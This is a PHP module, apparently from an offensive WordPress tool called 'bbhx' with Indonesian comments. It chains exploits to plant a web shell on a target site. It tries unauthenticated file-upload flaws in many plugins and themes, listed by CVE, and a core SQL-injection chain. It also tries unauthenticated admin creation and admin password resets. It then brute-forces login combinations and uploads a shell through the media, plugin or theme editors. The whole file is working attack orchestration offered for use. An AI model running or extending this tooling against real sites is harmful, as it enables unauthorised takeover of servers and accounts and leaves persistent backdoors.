<?php
/**
 * bbhx — acquire
 * orchestrator acquire_shell (urutan strategi unauth -> admin -> login)
 *
 * Mode koleksi (opsional, dipakai `auto --auto-full`): panggil dengan argumen ke-4 array kosong
 *   $cands = [];
 *   $first = acquire_shell($h, $opts, $recon, $cands);
 * Semua kandidat shell yang terverifikasi dikumpulin di $cands (maks 6), state TIDAK ditulis
 * (pemanggil yang pilih terbaik via auto_pick_shell lalu save_state). Tanpa argumen ke-4,
 * perilaku lama: berhenti di sukses pertama + save_state.
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ acquire shell (orchestrator)
function acquire_shell(Http $h, array $opts, array $recon = [], &$candidates = null) {
    $shellName = $opts['shell'] ?: 'bbhx.php';
    $uploadsUrl = $recon['uploads']['url'] ?? $h->u('/wp-content/uploads/');
    $collect = is_array($candidates);
    $cap = 6;
    // catat kandidat; return true = berhenti (non-koleksi selalu true, koleksi cuma kalau kena batas)
    $hit = function (array $shell) use (&$candidates, $collect, $h, $cap) {
        if ($collect) {
            $candidates[] = $shell;
            return count($candidates) >= $cap;
        }
        save_state($h->base, ['shell' => $shell]);
        return true;
    };

    // 0) cache / shell lama masih hidup?
    $st = load_state($h->base);
    if (!empty($st['shell']['url']) && verify_shell($h, $st['shell']['url'])) {
        ok('shell cache masih hidup: ' . $st['shell']['url']);
        if ($hit($st['shell'])) return $st['shell'];
    }

    // 1) wp-file-manager (jalur unauth) — cek juga via file utama kalau readme.txt gak ada
    $wfm = wfm_check($h, $recon['plugins'] ?? []);
    if (!empty($wfm['plugin']) && auto_slug_allowed('wp-file-manager', $opts)) {
        info('wp-file-manager terdeteksi' . (!empty($wfm['version']) ? ' v' . $wfm['version'] : '') . ' -> coba jalur elFinder (unauth)...');
        $url = try_elfinder($h, $uploadsUrl, $shellName);
        if ($url && verify_shell($h, $url)) {
            $shell = shell_stamp(['url' => $url, 'type' => 'elfinder (wp-file-manager)', 'user' => null]);
            if ($hit($shell)) return $shell;
        }
        if (!$collect || !$candidates) warn('jalur wp-file-manager gagal / connector terkunci');
    }

    // 1a) tema NasaTheme (Flozen < 1.5.1 / Zella < 2.6.3): wp_handle_upload + zip_packet_font -> unzip ke uploads/nasa-custom-fonts
    if (function_exists('nasa_font_themes')) {
        foreach (nasa_font_themes() as $slug => $tv) {
            if (!isset($recon['themes'][$slug])) continue;
            if (!auto_slug_allowed($slug, $opts)) { dbg('skip ' . $slug . ' (--only/--skip)'); continue; }
            $ver = $recon['themes'][$slug]['version'] ?? null;
            if ($ver !== null && version_compare($ver, $tv['fixed'], '>=')) {
                warn($slug . ' v' . $ver . ' sudah ditambal (fixed ' . $tv['fixed'] . ') -> skip');
                continue;
            }
            info($slug . ($ver ? ' v' . $ver : '') . ' terdeteksi -> coba ' . $tv['cve'] . ' font upload zip (unauth)...');
            $url = try_nasa_fonts($h, $slug, $shellName, false, $ver);
            if ($url && verify_shell($h, $url)) {
                $shell = shell_stamp(['url' => $url, 'type' => $slug . ' font upload (' . $tv['cve'] . ')', 'user' => null]);
                if ($hit($shell)) return $shell;
            }
            warn('jalur ' . $slug . ' gagal (butuh tema aktif + handler wp_handle_upload terbuka + single-site/zip diizinkan; versi < ' . $tv['fixed'] . ')');
        }
    }

    // 1b) plugin unauth lain di vuln_db (semua tanpa kredensial)
    $unauth = [
        ['slug' => 'simple-file-list', 'type' => 'simple-file-list (png -> php rename)',
         'fn' => function () use ($h) { return try_simplefilelist($h); },
         'hint' => 'butuh plugin aktif + folder wp-content/uploads/simple-file-list'],
        ['slug' => 'revslider', 'type' => 'revslider (update_plugin zip)',
         'fn' => function () use ($h, $shellName) { return try_revslider($h, $shellName); },
         'hint' => 'butuh plugin aktif + admin-ajax terbuka'],
        ['slug' => 'wp-symposium', 'type' => 'wp-symposium (UploadHandler)',
         'fn' => function () use ($h, $shellName) { return try_wpsymposium($h, $shellName); },
         'hint' => 'butuh endpoint server/php/index.php'],
        ['slug' => 'pro-elements', 'type' => 'pro-elements (CVE-2026-32475 form upload)',
         'fn' => function () use ($h, $shellName, $opts, $recon) {
             $v = $recon['plugins']['pro-elements']['version'] ?? null;
             return try_proelements($h, $shellName, $opts, $v !== null && version_compare($v, '4.2.1', '>'));
         },
         'hint' => 'butuh halaman published + Form widget + field File Upload non-required (versi <= 4.2.1)'],
        ['slug' => 'elementor-pro', 'type' => 'elementor-pro (CVE-2026-32475 form upload)',
         'fn' => function () use ($h, $shellName, $opts, $recon) {
             $v = $recon['plugins']['elementor-pro']['version'] ?? null;
             return try_proelements($h, $shellName, $opts, $v !== null && version_compare($v, '4.2.1', '>'));
         },
         'hint' => 'butuh halaman published + Form widget + field File Upload non-required (versi <= 4.2.1)'],
        ['slug' => 'forminator', 'type' => 'forminator (CVE-2026-15748 forged upload)',
         'fn' => function () use ($h, $shellName, $recon) {
             $v = $recon['plugins']['forminator']['version'] ?? null;
             return try_forminator($h, $shellName, $v !== null && version_compare($v, '1.56.1', '>'));
         },
         'hint' => 'butuh halaman form custom Forminator punya field Upload + Select (versi <= 1.56.1)'],
        ['slug' => 'ninja-forms-uploads', 'type' => 'ninja-forms-uploads (CVE-2026-0740 temp-name traversal)',
         'fn' => function () use ($h, $shellName, $recon) {
             $v = $recon['plugins']['ninja-forms-uploads']['version'] ?? null;
             return try_ninjaforms($h, $shellName, $v !== null && version_compare($v, '3.3.26', '>'), $v);
         },
         'hint' => 'butuh Ninja Forms + File Uploads aktif (versi <= 3.3.26)'],
        ['slug' => 'activitypub', 'type' => 'activitypub (CVE-2026-131965 emoji cache upload)',
         'heavy' => true, // spawn payload server + sleep ladder
         'fn' => function () use ($h, $opts, $recon, $uploadsUrl) {
             $v = $recon['plugins']['activitypub']['version'] ?? null;
             return try_activitypub($h, $opts, $uploadsUrl, $v !== null && version_compare($v, '9.4.3', '>'), $v);
         },
         'hint' => 'butuh plugin aktif + post komentar open + payload server ke-reach target (versi <= 9.4.4; atau --ap-url)'],
        ['slug' => 'gravityforms', 'type' => 'gravityforms (upload_tmp_file .php / form upload polyglot / copy_post_image .php)',
         'fn' => function () use ($h, $shellName, $opts, $recon, $uploadsUrl) {
             $v = $recon['plugins']['gravityforms']['version'] ?? null;
             $patched = $v !== null && version_compare($v, '3.2.1', '>');
             // CVE-2026-118130: upload_tmp_file (field hidden + allow-list segmen kosong) -> .php di tmp
             $url = gf_try_upload_tmp_file($h, $shellName, $opts, $uploadsUrl, $patched, $v);
             if ($url) return $url;
             $url = try_gravityforms($h, $shellName, $opts, $uploadsUrl, $patched, $v);
             if ($url) return $url;
             // CVE-2026-121566: form post (post_image) -> copy_post_image nge-copy .php ke media dir
             return gf_try_copy_post_image($h, $shellName, $opts, $uploadsUrl, $patched, $v);
         },
         'hint' => 'butuh halaman form GF: field File Upload hidden + allow-list segmen kosong (upload_tmp_file, <= 3.2.1), field File Upload (polyglot), ATAU field post_image (copy_post_image -> media dir .php; <= 3.2.2)'],
        ['slug' => 'wp-rocket', 'type' => 'wp-rocket (beacon font -> Host Fonts Locally)',
         'heavy' => true, // spawn TLS payload server
         'fn' => function () use ($h, $shellName, $opts, $recon, $uploadsUrl) {
             $v = $recon['plugins']['wp-rocket']['version'] ?? null;
             return try_wprocket($h, $shellName, $opts, $uploadsUrl, $v !== null && version_compare($v, '3.24.1', '>'), $v);
         },
         'hint' => 'butuh auto_preload_fonts + host_fonts_locally ON + nonce beacon di halaman + payload TLS server ke-reach target (atau --wpr-url)'],
        ['slug' => 'locateandfilter', 'type' => 'locateandfilter (CVE-2026-116625 cache-preview.json include)',
         'fn' => function () use ($h, $shellName, $recon, $uploadsUrl) {
             $v = $recon['plugins']['locateandfilter']['version'] ?? null;
             return try_locateandfilter($h, $shellName, $uploadsUrl, $v !== null && version_compare($v, '1.7.1', '>'), $v);
         },
         'hint' => 'butuh plugin aktif + target Linux (preview partial pecah path pakai "/") + uploads writable (versi <= 1.7.1)'],
    ];
    foreach ($unauth as $m) {
        if (!isset($recon['plugins'][$m['slug']])) continue;
        if (!auto_slug_allowed($m['slug'], $opts)) { dbg('skip ' . $m['slug'] . ' (--only/--skip)'); continue; }
        if ($collect && !empty($candidates) && !empty($m['heavy'])) {
            dbg('skip ' . $m['slug'] . ' (mode koleksi: sudah ada ' . count($candidates) . ' kandidat, vektor payload-server dilewati)');
            continue;
        }
        $ver = !empty($recon['plugins'][$m['slug']]['version']) ? ' v' . $recon['plugins'][$m['slug']]['version'] : '';
        info($m['slug'] . $ver . ' terdeteksi -> coba ' . $m['type'] . ' (unauth)...');
        $url = $m['fn']();
        if ($url && verify_shell($h, $url)) {
            $shell = shell_stamp(['url' => $url, 'type' => $m['type'], 'user' => null]);
            if ($hit($shell)) return $shell;
        }
        if (!$collect || !$candidates) warn('jalur ' . $m['slug'] . ' gagal (' . $m['hint'] . ')');
    }

    // 1b2) WP2Shell (CVE-2026-63030 + CVE-2026-60137): core unauth SQLi -> REST batch desync -> admin baru
    $w2sCreds = null;
    $wpVer = $recon['wp']['version'] ?? null;
    if (w2s_version_affected($wpVer) && !auto_slug_allowed('wp2shell', $opts)) {
        dbg('skip wp2shell (--only/--skip)');
    } elseif (w2s_version_affected($wpVer)) {
        info('WordPress ' . $wpVer . ' di rentang wp2shell (6.9.0-6.9.4 / 7.0.0-7.0.1) -> coba REST batch desync + SQLi...');
        if (!try_wp2shell($h, $w2sCreds)) {
            warn('jalur wp2shell gagal (butuh MySQL/MariaDB + object cache non-persistent + REST batch terbuka + post published)');
        }
    } else {
        dbg('wp2shell: versi WP ' . ($wpVer ?: '?') . ' di luar rentang rentan');
    }

    // 1c) ACF Extended (CVE-2025-13486): form[render] callable -> wp_insert_user = bikin admin baru tanpa login
    $acfeCreds = null;
    if (isset($recon['plugins']['acf-extended']) && auto_slug_allowed('acf-extended', $opts)) {
        $ver = $recon['plugins']['acf-extended']['version'] ?? null;
        info('acf-extended' . ($ver ? ' v' . $ver : '') . ' terdeteksi -> coba bikin admin unauth (CVE-2025-13486)...');
        if (!try_acfextended($h, $acfeCreds, $ver !== null && version_compare($ver, '0.9.1.1', '>'), $ver)) {
            warn('jalur acf-extended gagal (butuh halaman berisi form ACF Extended yg bocorin nonce; versi <= 0.9.1.1)');
        }
    }

    // 1d) The Events Calendar (CVE-2026-78006/78159): komentar event -> gadget/callable -> wp_update_user = reset password admin
    $tecCreds = null;
    if (isset($recon['plugins']['the-events-calendar']) && auto_slug_allowed('the-events-calendar', $opts)) {
        $ver = $recon['plugins']['the-events-calendar']['version'] ?? null;
        info('the-events-calendar' . ($ver ? ' v' . $ver : '') . ' terdeteksi -> coba reset admin unauth via komentar event...');
        $tecUsers = array_keys($recon['users'] ?? []);
        if (!try_tec($h, $tecCreds, $ver !== null && version_compare($ver, '6.17.3', '>'), $ver, $tecUsers)) {
            warn('jalur the-events-calendar gagal (butuh halaman event + komentar aktif + V2 template; versi <= 6.17.3)');
        }
    }

    // 2) dengan kredensial (bawaan -U/-P + akun admin hasil acf-extended / tec kalau ada)
    $users = $opts['users'] ?: [];
    $passes = $opts['pass'] ?: [];
    $combos = [];
    if ($acfeCreds) $combos[] = [$acfeCreds['user'], $acfeCreds['pass']];
    if ($tecCreds) $combos[] = [$tecCreds['user'], $tecCreds['pass']];
    if ($w2sCreds) $combos[] = [$w2sCreds['user'], $w2sCreds['pass']];
    if ($users && $passes) {
        foreach ($users as $u) foreach ($passes as $p) $combos[] = [$u, $p];
    }
    if ($combos) {
        info('coba login + pasang shell (' . count($combos) . ' kombinasi)...');
        $themes = [];
        if (!empty($recon['themes'])) $themes = array_keys($recon['themes']);
        foreach ($combos as $c) {
            list($u, $p) = $c;
            if (!wp_login($h, $u, $p)) { dbg("login gagal: $u/$p"); continue; }
            ok('login OK: ' . $u);
            $src = '';
            if ($acfeCreds && $u === $acfeCreds['user']) $src = ' [admin baru via acf-extended]';
            if ($tecCreds && $u === $tecCreds['user']) $src = ' [admin di-reset via the-events-calendar]';
            if ($w2sCreds && $u === $w2sCreds['user']) $src = ' [admin baru via wp2shell]';
            $attempts = [
                ['REST media upload', function () use ($h, $shellName) { return try_rest_media($h, $shellName); }],
                ['plugin zip upload', function () use ($h) { return try_plugin_upload($h); }],
                ['theme editor',      function () use ($h, $themes) { return try_theme_editor($h, $themes); }],
                ['plugin editor',     function () use ($h) { return try_plugin_editor($h); }],
            ];
            $comboHit = false;
            foreach ($attempts as $i => $a) {
                list($label, $fn) = $a;
                info("strategi: $label");
                $url = $fn();
                if ($url && verify_shell($h, $url)) {
                    $comboHit = true;
                    $shell = shell_stamp(['url' => $url, 'type' => $label . $src, 'user' => $u]);
                    if ($hit($shell)) return $shell;
                }
                dbg("$label: " . var_export($url, true) . ' (verif gagal)');
            }
            if (!$comboHit) warn("login $u OK tapi semua strategi upload/editor gagal");
        }
    } else {
        if (!$collect || !$candidates) {
            warn('tidak ada kredensial (-U/-P) dan jalur unauth juga gagal');
            dim('contoh: php bbhx.php -u ' . $h->base . ' shell -U admin -P <password>');
        }
    }
    if ($collect && !empty($candidates)) return $candidates[0];
    return null;
}
